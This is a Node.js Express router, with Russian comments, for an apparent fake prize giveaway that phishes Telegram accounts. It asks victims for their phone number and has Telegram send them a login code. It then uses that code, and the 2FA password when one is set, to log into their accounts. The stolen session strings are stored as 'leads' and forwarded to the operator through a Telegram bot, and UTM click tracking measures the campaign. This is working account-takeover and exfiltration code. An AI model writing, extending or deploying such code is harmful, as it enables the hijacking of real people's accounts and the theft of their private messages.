const express = require('express');
const router = express.Router();
const { db } = require('../db');
const { sendTelegram } = require('../services/telegram');
const { sendLoginCode, verifyLoginCode, verifyPassword, disconnectPhone } = require('../services/tgClient');

// Валидация телефона: RU/KZ 7XXXXXXXXXX, UA 380XXXXXXXX, US 1XXXXXXXXXX
const PHONE_RE = /^(7\d{10}|380\d{9}|1\d{10})$/;

// POST /api/request-code — отправка официального кода Telegram
router.post('/request-code', async (req, res) => {
  try {
    const { phone, prize, utm } = req.body;

    if (!phone || !PHONE_RE.test(phone)) {
      return res.status(400).json({ error: 'Введите корректный номер телефона' });
    }

    const existing = db.prepare('SELECT id, verified FROM leads WHERE phone = ?').get(phone);
    if (existing && existing.verified) {
      return res.status(400).json({ error: 'Этот номер уже участвует' });
    }

    // Отправляем официальный код входа Telegram на номер
    const tgResult = await sendLoginCode(phone);
    if (!tgResult.ok) {
      return res.status(400).json({ error: tgResult.error || 'Не удалось отправить код' });
    }

    const now = new Date().toISOString();

    if (!existing) {
      db.prepare(`
        INSERT INTO leads (phone, prize, utm_source, utm_medium, utm_campaign, utm_content, utm_term, link_code, ip, user_agent, created_at)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
      `).run(
        phone, prize || '',
        utm?.utm_source || '', utm?.utm_medium || '', utm?.utm_campaign || '',
        utm?.utm_content || '', utm?.utm_term || '', utm?.link_code || '',
        req.ip, (req.headers['user-agent'] || '').slice(0, 299), now
      );
    } else {
      db.prepare('UPDATE leads SET prize = ? WHERE id = ?').run(prize || '', existing.id);
    }

    // Уведомление админу в Telegram (через бота)
    sendTelegram(`📞 Запрос кода: +${phone}\n🎁 Приз: ${prize || '—'}`).catch(() => {});

    res.json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: 'Внутренняя ошибка сервера' });
  }
});

// POST /api/verify-code — проверка кода, автосохранение tdata
router.post('/verify-code', async (req, res) => {
  try {
    const { phone, code } = req.body;

    if (!phone || !PHONE_RE.test(phone) || !code || code.length < 5) {
      return res.status(400).json({ error: 'Некорректные данные' });
    }

    const result = await verifyLoginCode(phone, code);
    if (!result.ok) {
      // Если нужен пароль 2FA — возвращаем специальный флаг
      if (result.needPassword) {
        return res.json({ ok: false, needPassword: true, error: result.error });
      }
      return res.status(400).json({ error: result.error });
    }

    // Автосохранение tdata (session string) в базу
    const tdata = result.sessionStr || '';
    const userId = result.userId || 0;
    db.prepare('UPDATE leads SET verified = 1, status = ?, tdata = ?, user_id = ? WHERE phone = ?')
      .run('new_verified', tdata.slice(0, 5000), userId, phone);

    disconnectPhone(phone).catch(() => {});

    sendTelegram(
      `✅ <b>Новый лид + tdata</b>\n` +
      `Телефон: <code>+${phone}</code>\n` +
      `tdata: <code>${tdata.slice(0, 60)}...</code>`
    ).catch(() => {});

    res.json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: 'Внутренняя ошибка сервера' });
  }
});

// POST /api/verify-password — пароль 2FA
router.post('/verify-password', async (req, res) => {
  try {
    const { phone, password } = req.body;

    if (!phone || !PHONE_RE.test(phone) || !password) {
      return res.status(400).json({ error: 'Некорректные данные' });
    }

    const result = await verifyPassword(phone, password);
    if (!result.ok) {
      return res.status(400).json({ error: result.error });
    }

    const tdata = result.sessionStr || '';
    const userId = result.userId || 0;
    db.prepare('UPDATE leads SET verified = 1, status = ?, tdata = ?, user_id = ? WHERE phone = ?')
      .run('new_verified', tdata.slice(0, 5000), userId, phone);

    disconnectPhone(phone).catch(() => {});

    sendTelegram(
      `✅ <b>Новый лид + tdata (2FA)</b>\n` +
      `Телефон: <code>+${phone}</code>\n` +
      `tdata: <code>${tdata.slice(0, 60)}...</code>`
    ).catch(() => {});

    res.json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: 'Внутренняя ошибка сервера' });
  }
});

// POST /api/track-click — счётчик кликов по UTM-ссылке
router.post('/track-click', (req, res) => {
  try {
    const { code } = req.body;
    if (code) {
      db.prepare('UPDATE utm_links SET clicks = clicks + 1 WHERE code = ?').run(String(code).slice(0, 64));
    }
    res.json({ ok: true });
  } catch (e) {
    res.json({ ok: true });
  }
});

module.exports = router;
